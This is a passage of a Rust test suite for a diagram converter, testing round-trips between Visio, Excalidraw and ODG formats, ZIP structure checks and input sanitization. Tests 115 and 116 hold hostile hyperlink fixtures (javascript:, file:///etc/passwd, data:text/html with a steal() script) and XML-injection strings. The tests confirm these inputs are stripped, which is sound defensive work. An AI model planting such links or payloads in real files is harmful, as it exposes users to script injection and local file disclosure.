            r#"{"type":"other","version":2,"elements":[]}"#,
            r#"{"version":2,"elements":[]}"#,
            r#"{"type":null,"elements":[]}"#,
            r#"[]"#,
            r#""excalidraw""#,
            r#"{"type":"excalidraw","elements":{}}"#,
            r#"{"type":"excalidraw","elements":[]} trailing"#,
        ] {
            if excalidraw::read(bad.as_bytes()).is_ok() {
                return Err(format!("non-Excalidraw JSON was accepted: {bad}"));
            }
        }
        Ok(())
    });

    // 112. `.vsdx` + `.excalidraw` revision pair verified cleanly through `officina_convert` pipeline.
    r.run("vsdx-and-excalidraw-revision-pair-pipeline", || {
        // Revision 1: authored as `.vsdx` (2 nodes + 1 glued connector inside 1 container).
        let mut rev1 = Diagram::new();
        let mut p1 = Page::new(1, "Topology");
        let mut box_a = Shape::new_rect(1, 1.0, 3.0, 2.0, 1.0);
        box_a.name = "Frontend".into();
        box_a.text = ShapeText::plain("Frontend");
        let mut box_b = Shape::new_rect(2, 5.0, 3.0, 2.0, 1.0);
        box_b.name = "Backend".into();
        box_b.text = ShapeText::plain("Backend");
        let mut edge1 = Shape::new_connector(3, 3.0, 3.5, 5.0, 3.5);
        edge1.text = ShapeText::plain("HTTPS");
        p1.add_shape(box_a);
        p1.add_shape(box_b);
        p1.add_shape(edge1);
        p1.connects.push(Connect {
            from_sheet: 3,
            from_cell: "BeginX".into(),
            from_part: FROM_PART_BEGIN,
            to_sheet: 1,
            to_cell: "PinX".into(),
            to_part: TO_PART_WHOLE_SHAPE,
        });
        p1.connects.push(Connect {
            from_sheet: 3,
            from_cell: "EndX".into(),
            from_part: FROM_PART_END,
            to_sheet: 2,
            to_cell: "PinX".into(),
            to_part: TO_PART_WHOLE_SHAPE,
        });
        rev1.pages = vec![p1];

        let vsdx_rev1 = vsdx::write(&rev1, Vec::new()).map_err(|e| format!("vsdx::write rev1: {e}"))?;
        let unp_vsdx = launch::unprotect("vsdx", vsdx_rev1, None)?;
        let (doc_rev1, _) = vsdx::read(&unp_vsdx).map_err(|e| format!("vsdx::read rev1: {e}"))?;
        let od_rev1 = write_diagram(&doc_rev1, None).map_err(|e| format!("write .odiagram rev1: {e}"))?;
        let native_rev1 = read_diagram(&od_rev1).map_err(|e| format!("read .odiagram rev1: {e}"))?;
        assert_diagram_finite(&native_rev1, "rev1-vsdx")?;

        // Revision 2: exported to `.excalidraw`, evolved with a new Cache node + arrow, and re-imported!
        let mut rev2_model = native_rev1.clone();
        let mut cache = Shape::new_rect(10, 5.0, 1.0, 2.0, 0.9);
        cache.name = "Cache".into();
        cache.text = ShapeText::plain("Redis Cache");
        let mut edge2 = Shape::new_connector(11, 6.0, 3.0, 6.0, 1.9);
        edge2.text = ShapeText::plain("cache");
        rev2_model.pages[0].add_shape(cache);
        rev2_model.pages[0].add_shape(edge2);
        rev2_model.pages[0].connects.push(Connect {
            from_sheet: 11,
            from_cell: "BeginX".into(),
            from_part: FROM_PART_BEGIN,
            to_sheet: 2,
            to_cell: "PinX".into(),
            to_part: TO_PART_WHOLE_SHAPE,
        });
        rev2_model.pages[0].connects.push(Connect {
            from_sheet: 11,
            from_cell: "EndX".into(),
            from_part: FROM_PART_END,
            to_sheet: 10,
            to_cell: "PinX".into(),
            to_part: TO_PART_WHOLE_SHAPE,
        });

        let ex_rev2 = excalidraw::write(&rev2_model).map_err(|e| format!("excalidraw::write rev2: {e}"))?;
        let unp_ex = launch::unprotect("excalidraw", ex_rev2.clone(), None)?;
        if unp_ex != ex_rev2 {
            return Err("launch::unprotect mutated Excalidraw bytes".into());
        }
        let (doc_rev2, loaded_rev2) = excalidraw::read(&unp_ex).map_err(|e| format!("excalidraw::read rev2: {e}"))?;
        let od_rev2 = write_diagram(&doc_rev2, None).map_err(|e| format!("write .odiagram rev2: {e}"))?;
        let native_rev2 = read_diagram(&od_rev2).map_err(|e| format!("read .odiagram rev2: {e}"))?;
        assert_diagram_finite(&native_rev2, "rev2-excalidraw")?;

        if loaded_rev2.shapes != 5 || loaded_rev2.connects != 4 {
            return Err(format!("rev2 stats mismatch: shapes={} connects={}", loaded_rev2.shapes, loaded_rev2.connects));
        }
        if native_rev1.pages[0].shapes.len() != 3 || native_rev2.pages[0].shapes.len() != 5 {
            return Err(format!(
                "revision pair shape delta unexpected: rev1={} rev2={}",
                native_rev1.pages[0].shapes.len(),
                native_rev2.pages[0].shapes.len()
            ));
        }
        assert_contains_labels(&native_rev1, &["Frontend", "Backend", "HTTPS"], "rev1-vsdx")?;
        assert_contains_labels(&native_rev2, &["Frontend", "Backend", "HTTPS", "Redis Cache", "cache"], "rev2-excalidraw")?;
        if draw_page(&native_rev1, 0, &StubFonts, &DrawOptions::default()).is_empty()
            || draw_page(&native_rev2, 0, &StubFonts, &DrawOptions::default()).is_empty()
        {
            return Err("draw_page produced 0 items on revision pair".into());
        }
        Ok(())
    });

    // 113. `.odg` ODF 1.3 multi-page write -> read round-trip (shapes, glued connectors,
    //      layers, gradients/dashes/arrowheads, safe `https://` hyperlink, embedded PNG).
    r.run("odg-multipage-rich-write-read-roundtrip", || {
        const PNG_1X1: &[u8] = &[
            0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0x00, 0x00, 0x00, 0x0D,
            0x49, 0x48, 0x44, 0x52, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x01,
            0x08, 0x02, 0x00, 0x00, 0x00, 0x90, 0x77, 0x53, 0xDE, 0x00, 0x00, 0x00,
            0x0C, 0x49, 0x44, 0x41, 0x54, 0x08, 0xD7, 0x63, 0xF8, 0xCF, 0xC0, 0x00,
            0x00, 0x03, 0x01, 0x01, 0x00, 0x18, 0xDD, 0x8D, 0xB0, 0x00, 0x00, 0x00,
            0x00, 0x49, 0x45, 0x4E, 0x44, 0xAE, 0x42, 0x60, 0x82,
        ];
        let mut doc = Diagram::new();
        doc.title = "ODG Multi-Page Fidelity".into();
        let mid = doc
            .add_media("image/png", PNG_1X1.to_vec(), 1, 1)
            .map_err(|e| e.to_string())?;

        let mut p1 = Page::new(1, "Architecture");
        p1.width_in = 12.0;
        p1.height_in = 8.0;
        p1.layers.push(Layer {
            id: 0,
            name: "Services".into(),
            visible: true,
            print: true,
            lock: false,
            ..Default::default()
        });
        p1.layers.push(Layer {
            id: 1,
            name: "Annotations".into(),
            visible: false,
            print: true,
            lock: true,
            ..Default::default()
        });

        let mut api = Shape::new_rect(10, 1.0, 4.5, 2.5, 1.2);
        api.name = "ApiGateway".into();
        api.layer_members = vec![0];
        api.style.fill = Some(Fill::Linear {
            stops: vec![
                GradientStop { pos: 0.0, color: Color::rgb(0x25, 0x63, 0xEB) },
                GradientStop { pos: 1.0, color: Color::rgb(0x60, 0xA5, 0xFA) },
            ],
            angle_deg: 45.0,
        });
        api.style.stroke = Some(Stroke {
            color: Some(Color::rgb(0x1E, 0x3A, 0x8A)),
            width_pt: 2.0,
            dash: DashPattern::Dash,
            rounding_in: 0.15,
            ..Default::default()
        });
        api.text = ShapeText::plain("API Gateway");
        api.hyperlinks.push(Hyperlink {
            name: "Docs".into(),
            description: String::new(),
            address: "https://atrium.example/api-docs".into(),
            sub_address: String::new(),
            new_window: true,
        });

        let mut db = Shape::new_rect(11, 6.0, 4.5, 2.2, 1.2);
        db.name = "PrimaryDB".into();
        db.layer_members = vec![1];
        db.geoms = vec![GeomSection::unit_ellipse(2.2, 1.2)];
        db.style.fill = Some(Fill::Solid(Color::rgb(0x16, 0xA3, 0x4A)));
        db.text = ShapeText::plain("Primary DB");

        let mut conn = Shape::new_connector(12, 3.5, 5.1, 6.0, 5.1);
        conn.name = "RpcLink".into();
        conn.layer_members = vec![0];
        conn.style.stroke = Some(Stroke {
            color: Some(Color::rgb(0x11, 0x18, 0x27)),
            width_pt: 1.5,
            dash: DashPattern::DashDot,
            end_arrow: 4,
            ..Default::default()
        });
        conn.text = ShapeText::plain("gRPC");

        let mut img = Shape::new_rect(13, 1.0, 1.5, 1.5, 1.5);
        img.name = "BadgePNG".into();
        img.kind = ShapeKind::Foreign { media: Some(mid) };

        p1.add_shape(api);
        p1.add_shape(db);
        p1.add_shape(conn);
        p1.add_shape(img);
        p1.connects.push(Connect {
            from_sheet: 12,
            from_cell: "BeginX".into(),
            from_part: FROM_PART_BEGIN,
            to_sheet: 10,
            to_cell: "Connections.X2".into(),
            to_part: TO_PART_CONNECTION_BASE + 1,
        });
        p1.connects.push(Connect {
            from_sheet: 12,
            from_cell: "EndX".into(),
            from_part: FROM_PART_END,
            to_sheet: 11,
            to_cell: "PinX".into(),
            to_part: TO_PART_WHOLE_SHAPE,
        });

        let mut p2 = Page::new(2, "DataFlow");
        p2.width_in = 10.0;
        p2.height_in = 7.0;
        let mut dec = Shape::new_rect(20, 1.5, 3.0, 2.0, 1.4);
        dec.name = "Router".into();
        dec.geoms = vec![GeomSection {
            ix: 0,
            rows: vec![GeomRow::Preset { name: "diamond".into(), adj: Vec::new() }],
            ..Default::default()
        }];
        dec.style.fill = Some(Fill::Solid(Color::rgb(0xEA, 0x58, 0x0C)));
        dec.text = ShapeText::plain("Router");
        let mut sink = Shape::new_rect(21, 5.5, 3.0, 2.0, 1.2);
        sink.name = "Warehouse".into();
        sink.text = ShapeText::plain("Warehouse");
        let mut edge2 = Shape::new_connector(22, 3.5, 3.7, 5.5, 3.6);
        edge2.style.stroke = Some(Stroke {
            color: Some(Color::rgb(0x37, 0x41, 0x51)),
            width_pt: 1.5,
            end_arrow: 4,
            ..Default::default()
        });
        edge2.text = ShapeText::plain("Stream");
        p2.add_shape(dec);
        p2.add_shape(sink);
        p2.add_shape(edge2);
        p2.connects.push(Connect {
            from_sheet: 22,
            from_cell: "BeginX".into(),
            from_part: FROM_PART_BEGIN,
            to_sheet: 20,
            to_cell: "PinX".into(),
            to_part: TO_PART_WHOLE_SHAPE,
        });
        p2.connects.push(Connect {
            from_sheet: 22,
            from_cell: "EndX".into(),
            from_part: FROM_PART_END,
            to_sheet: 21,
            to_cell: "PinX".into(),
            to_part: TO_PART_WHOLE_SHAPE,
        });
        doc.pages = vec![p1, p2];

        let odg1 = odg::write_bytes(&doc)?;
        let (rt1, loaded1) = odg::read(&odg1).map_err(|e| e.to_string())?;
        assert_diagram_finite(&rt1, "odg-113-rt1")?;
        if loaded1.pages != 2 || rt1.pages.len() != 2 {
            return Err(format!("expected 2 pages, got {}", rt1.pages.len()));
        }
        if rt1.media.is_empty() {
            return Err("embedded PNG lost on ODG round-trip".into());
        }
        let rp1 = &rt1.pages[0];
        let rp2 = &rt1.pages[1];
        if rp1.name != "Architecture" || rp2.name != "DataFlow" {
            return Err(format!("page names drifted: {}, {}", rp1.name, rp2.name));
        }
        if (rp1.width_in - 12.0).abs() > 0.05 || (rp2.width_in - 10.0).abs() > 0.05 {
            return Err("page dimensions drifted on multi-page ODG".into());
        }
        if rp1.connects.len() != 2 || rp2.connects.len() != 2 {
            return Err(format!("connects lost: p1={} p2={}", rp1.connects.len(), rp2.connects.len()));
        }
        let ann_layer = rp1
            .layers
            .iter()
            .find(|l| l.name == "Annotations")
            .ok_or("Annotations layer lost")?;
        if ann_layer.visible || !ann_layer.lock {
            return Err(format!("Annotations layer flags drifted: vis={} lock={}", ann_layer.visible, ann_layer.lock));
        }
        let rt_api = rp1
            .shapes
            .iter()
            .find(|s| s.name == "ApiGateway")
            .ok_or("ApiGateway shape lost")?;
        if !matches!(rt_api.style.fill, Some(Fill::Linear { .. })) {
            return Err("linear gradient fill lost".into());
        }
        if rt_api.style.stroke.as_ref().map(|s| &s.dash) != Some(&DashPattern::Dash) {
            return Err("dash pattern lost".into());
        }
        if rt_api.hyperlinks.first().map(|h| h.address.as_str()) != Some("https://atrium.example/api-docs") {
            return Err(format!("safe https hyperlink lost: {:?}", rt_api.hyperlinks));
        }
        let rt_conn = rp1
            .shapes
            .iter()
            .find(|s| s.name == "RpcLink")
            .ok_or("RpcLink connector lost")?;
        if rt_conn.text.plain_string() != "gRPC" {
            return Err(format!("connector midpoint label lost: {}", rt_conn.text.plain_string()));
        }
        if rt_conn.style.stroke.as_ref().map(|s| s.end_arrow).unwrap_or(0) == 0 {
            return Err("connector end arrowhead lost".into());
        }

        // Double round-trip through `.odiagram` -> `.odg` -> `.odiagram`.
        let nat1 = write_diagram(&rt1, None).map_err(|e| e.to_string())?;
        let d_nat1 = read_diagram(&nat1).map_err(|e| e.to_string())?;
        let odg2 = odg::write_bytes(&d_nat1)?;
        let (rt2, _) = odg::read(&odg2).map_err(|e| e.to_string())?;
        let nat2 = write_diagram(&rt2, None).map_err(|e| e.to_string())?;
        let d_nat2 = read_diagram(&nat2).map_err(|e| e.to_string())?;
        assert_diagram_finite(&d_nat2, "odg-113-rt2")?;
        assert_contains_labels(&d_nat2, &["API Gateway", "Primary DB", "gRPC", "Router", "Warehouse", "Stream"], "odg-113-rt2")?;
        if draw_page(&d_nat2, 0, &StubFonts, &DrawOptions::default()).is_empty()
            || draw_page(&d_nat2, 1, &StubFonts, &DrawOptions::default()).is_empty()
        {
            return Err("draw_page produced 0 items after ODG double round-trip".into());
        }
        Ok(())
    });

    // 114. `.odg` ZIP structure verification (`mimetype` entry #0 stored uncompressed,
    //      exact ODF MIME string, no extra fields, valid `META-INF/manifest.xml` and `meta.xml`).
    r.run("odg-zip-structure-mimetype-and-manifest", || {
        const PNG_1X1: &[u8] = &[
            0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0x00, 0x00, 0x00, 0x0D,
            0x49, 0x48, 0x44, 0x52, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x01,
            0x08, 0x02, 0x00, 0x00, 0x00, 0x90, 0x77, 0x53, 0xDE, 0x00, 0x00, 0x00,
            0x0C, 0x49, 0x44, 0x41, 0x54, 0x08, 0xD7, 0x63, 0xF8, 0xCF, 0xC0, 0x00,
            0x00, 0x03, 0x01, 0x01, 0x00, 0x18, 0xDD, 0x8D, 0xB0, 0x00, 0x00, 0x00,
            0x00, 0x49, 0x45, 0x4E, 0x44, 0xAE, 0x42, 0x60, 0x82,
        ];
        let mut doc = Diagram::new();
        doc.title = "ODF Package & Spec <Check>".into();
        doc.comment_authors.push(CommentAuthor {
            id: 1,
            name: "Atrium QA & Team".into(),
            initials: "AQ".into(),
        });
        let mid = doc
            .add_media("image/png", PNG_1X1.to_vec(), 1, 1)
            .map_err(|e| e.to_string())?;
        let mut s1 = Shape::new_rect(10, 1.0, 2.0, 2.0, 1.0);
        s1.name = "SpecBox".into();
        s1.text = ShapeText::plain("ODF 1.3");
        let mut pic = Shape::new_rect(11, 4.0, 2.0, 1.5, 1.5);
        pic.name = "EmbeddedIcon".into();
        pic.kind = ShapeKind::Foreign { media: Some(mid) };
        doc.pages[0].add_shape(s1);
        doc.pages[0].add_shape(pic);

        let bytes = odg::write_bytes(&doc)?;
        let mime_len = odg::MIME_ODG.len();
        if bytes.len() < 38 + mime_len {
            return Err("ODG ZIP too short".into());
        }
        // Raw local file header verification per ODF 1.3 §3.3.
        if &bytes[0..4] != b"PK\x03\x04" {
            return Err("ZIP does not start with local file header signature".into());
        }
        let method = u16::from_le_bytes([bytes[8], bytes[9]]);
        let name_len = u16::from_le_bytes([bytes[26], bytes[27]]) as usize;
        let extra_len = u16::from_le_bytes([bytes[28], bytes[29]]) as usize;
        if method != 0 || name_len != 8 || extra_len != 0 {
            return Err(format!("mimetype header non-compliant: method={method} name_len={name_len} extra_len={extra_len}"));
        }
        if &bytes[30..38] != b"mimetype" || &bytes[38..38 + mime_len] != odg::MIME_ODG.as_bytes() {
            return Err("mimetype entry bytes mismatch ODF 1.3 magic offset".into());
        }

        let arch = Archive::open(&bytes).map_err(|e| e.to_string())?;
        if arch.entries.first().map(|e| e.name.as_str()) != Some("mimetype") {
            return Err("entry #0 is not mimetype".into());
        }
        if arch.entries[0].compressed != mime_len as u64 || arch.entries[0].size != mime_len as u64 {
            return Err("mimetype entry is compressed".into());
        }
        let manifest_bytes = arch
            .read_name("META-INF/manifest.xml")
            .map_err(|e| e.to_string())?
            .ok_or("missing META-INF/manifest.xml")?;
        let manifest_el = officina_convert::xml::parse(&manifest_bytes)?;
        if manifest_el.name != "manifest:manifest" {
            return Err(format!("unexpected manifest root: {}", manifest_el.name));
        }
        let paths: Vec<String> = manifest_el
            .children("manifest:file-entry")
            .filter_map(|e| e.attr("manifest:full-path").map(str::to_string))
            .collect();
        for required in ["/", "content.xml", "styles.xml", "meta.xml", &format!("Pictures/media{mid}.png")] {
            if !paths.iter().any(|p| p == required) {
                return Err(format!("manifest missing {required}: {paths:?}"));
            }
        }
        let meta_bytes = arch
            .read_name("meta.xml")
            .map_err(|e| e.to_string())?
            .ok_or("missing meta.xml")?;
        let meta_el = officina_convert::xml::parse(&meta_bytes)?;
        let office_meta = meta_el.child("office:meta").ok_or("missing office:meta")?;
        if office_meta.child("dc:title").map(|e| e.text()) != Some("ODF Package & Spec <Check>".into()) {
            return Err("meta.xml dc:title mismatch".into());
        }
        if office_meta.child("dc:creator").map(|e| e.text()) != Some("Atrium QA & Team".into()) {
            return Err("meta.xml dc:creator mismatch".into());
        }
        let content_bytes = arch
            .read_name("content.xml")
            .map_err(|e| e.to_string())?
            .ok_or("missing content.xml")?;
        let content_str = std::str::from_utf8(&content_bytes).map_err(|_| "content.xml not UTF-8")?;
        if !content_str.contains("<svg:title>SpecBox</svg:title>") {
            return Err("missing <svg:title> shape name in content.xml".into());
        }
        Ok(())
    });

    // 115. `.odg` adversarial hostile `<draw:a xlink:href="javascript:alert(1)">` + `file:///etc/passwd`
    //      + `data:text/html` refusal (fixed path-free `Kind::Inert` note, zero hostile URL leak!).
    r.run("odg-adversarial-hostile-hyperlinks-refusal", || {
        let content = br#"<?xml version="1.0" encoding="UTF-8"?>
<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" xmlns:draw="urn:oasis:names:tc:opendocument:xmlns:drawing:1.0" xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0" xmlns:svg="urn:oasis:names:tc:opendocument:xmlns:svg-compatible:1.0" xmlns:xlink="http://www.w3.org/1999/xlink">
  <office:body><office:drawing><draw:page draw:name="HostileLinks">
    <draw:a xlink:type="simple" xlink:href="javascript:alert(1)">
      <draw:rect draw:name="JsBox" svg:x="1cm" svg:y="1cm" svg:width="2cm" svg:height="1cm"><text:p>JS</text:p></draw:rect>
    </draw:a>
    <draw:a xlink:type="simple" xlink:href="file:///etc/passwd">
      <draw:rect draw:name="FileBox" svg:x="4cm" svg:y="1cm" svg:width="2cm" svg:height="1cm"><text:p>File</text:p></draw:rect>
    </draw:a>
    <draw:a xlink:type="simple" xlink:href="data:text/html,&lt;script&gt;steal()&lt;/script&gt;">
      <draw:rect draw:name="DataBox" svg:x="7cm" svg:y="1cm" svg:width="2cm" svg:height="1cm"><text:p>Data</text:p></draw:rect>
    </draw:a>
    <draw:a xlink:type="simple" xlink:href="https://safe.atrium.example/ok">
      <draw:rect draw:name="SafeHttps" svg:x="1cm" svg:y="3cm" svg:width="2cm" svg:height="1cm">
        <text:p><text:a xlink:href="javascript:inline_leak()">Safe</text:a></text:p>
      </draw:rect>
    </draw:a>
    <draw:a xlink:type="simple" xlink:href="mailto:security@atrium.example">
      <draw:rect draw:name="SafeMailto" svg:x="4cm" svg:y="3cm" svg:width="2cm" svg:height="1cm"><text:p>Mail</text:p></draw:rect>
    </draw:a>
  </draw:page></office:drawing></office:body>
</office:document-content>"#;
        let pkg = minimal_pkg(&[
            ("mimetype", odg::MIME_ODG.as_bytes()),
            ("content.xml", content),
        ]);
        let (doc, loaded) = odg::read(&pkg).map_err(|e| e.to_string())?;
        let p = &doc.pages[0];
        for evil in ["JsBox", "FileBox", "DataBox"] {
            let sh = p
                .shapes
                .iter()
                .find(|s| s.name == evil)
                .ok_or_else(|| format!("missing {evil}"))?;
            if !sh.hyperlinks.is_empty() {
                return Err(format!("hostile hyperlink survived on {evil}: {:?}", sh.hyperlinks));
            }
        }
        let safe_https = p
            .shapes
            .iter()
            .find(|s| s.name == "SafeHttps")
            .ok_or("missing SafeHttps")?;
        if safe_https.hyperlinks.first().map(|h| h.address.as_str()) != Some("https://safe.atrium.example/ok") {
            return Err(format!("SafeHttps link lost: {:?}", safe_https.hyperlinks));
        }
        let safe_mail = p
            .shapes
            .iter()
            .find(|s| s.name == "SafeMailto")
            .ok_or("missing SafeMailto")?;
        if safe_mail.hyperlinks.first().map(|h| h.address.as_str()) != Some("mailto:security@atrium.example") {
            return Err(format!("SafeMailto link lost: {:?}", safe_mail.hyperlinks));
        }
        let lines = loaded.report.lines();
        if !lines.iter().any(|l| l.starts_with("inert\t4\t") && l.contains("disallowed ODG hyperlink scheme removed")) {
            return Err(format!("expected 4 Kind::Inert hyperlink notes, got: {lines:?}"));
        }
        for forbidden in ["javascript:", "alert(1)", "file://", "/etc/passwd", "data:text/html", "steal()", "inline_leak"] {
            if lines.iter().any(|l| l.contains(forbidden)) {
                return Err(format!("hostile URL leaked into report: {forbidden} in {lines:?}"));
            }
        }

        // Writer-side refusal: hostile schemes in Diagram must never enter emitted ODG XML.
        let mut out_doc = Diagram::new();
        let mut bad_s = Shape::new_rect(10, 1.0, 1.0, 2.0, 1.0);
        bad_s.name = "WriterFilter".into();
        for addr in ["javascript:alert(1)", "file:///etc/passwd", "data:text/html,evil"] {
            bad_s.hyperlinks.push(Hyperlink {
                name: "Bad".into(),
                description: String::new(),
                address: addr.into(),
                sub_address: String::new(),
                new_window: true,
            });
        }
        bad_s.hyperlinks.push(Hyperlink {
            name: "Ok".into(),
            description: String::new(),
            address: "http://ok.atrium.example/page".into(),
            sub_address: String::new(),
            new_window: true,
        });
        out_doc.pages[0].add_shape(bad_s);
        let odg_out = odg::write_bytes(&out_doc)?;
        let arch = Archive::open(&odg_out).map_err(|e| e.to_string())?;
        let xml = String::from_utf8(
            arch.read_name("content.xml")
                .map_err(|e| e.to_string())?
                .ok_or("missing content.xml")?,
        )
        .map_err(|_| "content.xml not UTF-8")?;
        for forbidden in ["javascript:", "file://", "/etc/passwd", "data:text/html"] {
            if xml.contains(forbidden) {
                return Err(format!("odg::write leaked hostile URL fragment: {forbidden}"));
            }
        }
        if !xml.contains(r#"xlink:href="http://ok.atrium.example/page""#) {
            return Err("odg::write dropped safe http:// fallback hyperlink".into());
        }
        Ok(())
    });

    // 116. `.odg` writer extreme float (`NaN`/`Inf`/`1e303`) & XML-injection (`]]>`, `<script>`,
    //      control chars) sanitization check + `MAX_ODG_EXPORT_BYTES` enforcement.
    r.run("odg-writer-extreme-floats-xml-injection-sanitization", || {
        let mut doc = Diagram::new();
        doc.title = "Doc ]]> <script>alert(1)</script>\x00\x07\x1b".into();
        doc.comment_authors.push(CommentAuthor {
            id: 1,
            name: "Author ]]> <img onerror=x>\x0b".into(),
            initials: "A".into(),
        });
        let mut p = Page::new(1, "Page ]]> <script>p</script>\x00");
        p.width_in = f64::NAN;
        p.height_in = 1e303;
        p.layers.push(Layer {
            id: 0,
            name: "Layer & ]]> <tag>\x07".into(),
            visible: true,
            print: true,
            ..Default::default()
        });
        let mut s1 = Shape::new_rect(10, f64::NAN, f64::INFINITY, 1e303, f64::NEG_INFINITY);
        s1.xform.angle = 1e303;
        s1.xform.loc_pin_x = f64::NEG_INFINITY;
        s1.xform.loc_pin_y = f64::NAN;
        s1.name = "Rect ]]> <script>bad()</script>\x00\x08".into();
        s1.layer_members = vec![0];
        s1.style.fill = Some(Fill::Linear {
            stops: vec![
                GradientStop { pos: f32::NAN, color: Color::rgb(0x11, 0x22, 0x33) },
                GradientStop { pos: f32::INFINITY, color: Color::rgb(0x44, 0x55, 0x66) },
            ],
            angle_deg: f64::NAN,
        });
        s1.style.stroke = Some(Stroke {
            color: Some(Color::rgb(0x00, 0x00, 0x00)),
            width_pt: 1e303,
            rounding_in: f64::INFINITY,
            dash: DashPattern::Custom(vec![f64::NAN, 1e303, f64::NEG_INFINITY], 0.0),
            ..Default::default()
        });
        s1.style.shadow = Some(Shadow {
            color: Color::rgb(0x00, 0x00, 0x00),
            offset_x_in: f64::INFINITY,
            offset_y_in: f64::NAN,
            blur_pt: 1e303,
            opacity: f32::NAN,
        });
        s1.text = ShapeText::plain("Text ]]> <script>xss()</script> & \"quotes\"\x00\x07\x1b");
        if let Some(cs) = s1.text.char_styles.first_mut() {
            cs.font = "Font's ]]> <bad>\x00".into();
            cs.size_pt = 1e303;
        }
        if let Some(ps) = s1.text.para_styles.first_mut() {
            ps.line_spacing = f64::NAN;
            ps.space_before_pt = f64::INFINITY;
        }

        let mut c1 = Shape::new_connector(11, f64::NAN, 1e303, f64::NEG_INFINITY, f64::INFINITY);
        c1.name = "Conn ]]> <script>".into();
        c1.text = ShapeText::plain("Edge ]]> <tag>");

        p.add_shape(s1);
        p.add_shape(c1);
        doc.pages = vec![p];

        let bytes = odg::write_bytes(&doc)?;
        let arch = Archive::open(&bytes).map_err(|e| e.to_string())?;
        for part in ["content.xml", "styles.xml", "meta.xml", "META-INF/manifest.xml"] {
            let raw = arch
                .read_name(part)
                .map_err(|e| e.to_string())?
                .ok_or_else(|| format!("missing {part}"))?;
            let xml = std::str::from_utf8(&raw).map_err(|_| format!("{part} not UTF-8"))?;
            if xml.contains("NaN") || xml.contains("infcm") || xml.contains("infpt") || xml.contains("Inf") {
                return Err(format!("{part} leaked non-finite float token"));
            }
            if xml.contains("]]>") || xml.contains("<script>") {
                return Err(format!("{part} leaked unescaped XML injection token"));
            }
            if raw.iter().any(|&b| b == 0 || b == 7 || b == 8 || b == 0x0b || b == 0x1b) {
                return Err(format!("{part} leaked illegal XML 1.0 control byte"));
            }
            let _ = officina_convert::xml::parse(&raw)
                .map_err(|e| format!("{part} failed XML parse: {e}"))?;
        }
        let (rt, _) = odg::read(&bytes).map_err(|e| format!("odg::read sanitized output failed: {e}"))?;
        assert_diagram_finite(&rt, "odg-116-sanitized")?;
        let nat = write_diagram(&rt, None).map_err(|e| e.to_string())?;
        let rt_nat = read_diagram(&nat).map_err(|e| e.to_string())?;
        assert_diagram_finite(&rt_nat, "odg-116-native")?;

        // Verify MAX_ODG_EXPORT_BYTES (32 MiB) enforcement.
        let mut huge = Diagram::new();
        let m1 = huge
            .add_media("image/png", vec![0x55; 16 << 20], 100, 100)
            .map_err(|e| e.to_string())?;
        let m2 = huge
            .add_media("image/png", vec![0x66; 16 << 20], 100, 100)
            .map_err(|e| e.to_string())?;
        let m3 = huge
            .add_media("image/png", vec![0x77; 1 << 20], 100, 100)
            .map_err(|e| e.to_string())?;
        for (i, mid) in [m1, m2, m3].into_iter().enumerate() {
            let mut sh = Shape::new_rect(10 + i as u32, 1.0, 1.0, 2.0, 2.0);
            sh.kind = ShapeKind::Foreign { media: Some(mid) };
            huge.pages[0].add_shape(sh);
        }
        if odg::write_bytes(&huge).is_ok() {
            return Err("odg::write exceeded MAX_ODG_EXPORT_BYTES without returning error".into());
        }
        Ok(())
    });

    // 117. `.vsdx` -> `.odiagram` -> `.odg` -> `.odiagram` cross-format round-trip.
    r.run("vsdx-to-odiagram-to-odg-to-odiagram", || {
        let mut src = Diagram::new();
        src.title = "VSDX to ODG Bridge".into();
        let mut p = Page::new(1, "Topology");
        let mut a = Shape::new_rect(1, 1.0, 4.0, 2.2, 1.1);
        a.name = "LoadBalancer".into();
        a.text = ShapeText::plain("Load Balancer");
        a.style.fill = Some(Fill::Solid(Color::rgb(0x25, 0x63, 0xEB)));
        let mut b = Shape::new_rect(2, 5.2, 4.0, 2.2, 1.1);
        b.name = "AppCluster".into();
        b.text = ShapeText::plain("App Cluster");
        b.style.fill = Some(Fill::Solid(Color::rgb(0x08, 0x91, 0xB2)));
        let mut e = Shape::new_connector(3, 3.2, 4.55, 5.2, 4.55);
        e.text = ShapeText::plain("TLS 1.3");
        e.style.stroke = Some(Stroke {
            color: Some(Color::rgb(0x1A, 0x1D, 0x21)),
            width_pt: 1.5,
            end_arrow: 4,
            ..Default::default()
        });
        p.add_shape(a);
        p.add_shape(b);
        p.add_shape(e);
        p.connects.push(Connect {
            from_sheet: 3,
            from_cell: "BeginX".into(),
            from_part: FROM_PART_BEGIN,
            to_sheet: 1,
            to_cell: "PinX".into(),
            to_part: TO_PART_WHOLE_SHAPE,
        });
        p.connects.push(Connect {
            from_sheet: 3,
            from_cell: "EndX".into(),
            from_part: FROM_PART_END,
            to_sheet: 2,
            to_cell: "PinX".into(),
            to_part: TO_PART_WHOLE_SHAPE,
        });
        src.pages = vec![p];

        let vsdx_bytes = vsdx::write(&src, Vec::new()).map_err(|e| format!("vsdx::write: {e}"))?;
        let (d1, _) = vsdx::read(&vsdx_bytes).map_err(|e| format!("vsdx::read: {e}"))?;
        let od1 = write_diagram(&d1, None).map_err(|e| format!("write .odiagram 1: {e}"))?;
        let d2 = read_diagram(&od1).map_err(|e| format!("read .odiagram 1: {e}"))?;
        let odg_bytes = odg::write_bytes(&d2)?;
        let (d3, _) = odg::read(&odg_bytes).map_err(|e| format!("odg::read: {e}"))?;
        let od2 = write_diagram(&d3, None).map_err(|e| format!("write .odiagram 2: {e}"))?;
        let d4 = read_diagram(&od2).map_err(|e| format!("read .odiagram 2: {e}"))?;

        assert_diagram_finite(&d4, "vsdx-odg-rt")?;
        assert_contains_labels(&d4, &["Load Balancer", "App Cluster", "TLS 1.3"], "vsdx-odg-rt")?;
        if d4.pages[0].shapes.len() < 3 || d4.pages[0].connects.len() < 2 {
            return Err(format!(
                "vsdx->odg lost topology: shapes={} connects={}",
                d4.pages[0].shapes.len(),
                d4.pages[0].connects.len()
            ));
        }
        if draw_page(&d4, 0, &StubFonts, &DrawOptions::default()).is_empty() {
            return Err("draw_page produced 0 items after vsdx->odg".into());
        }
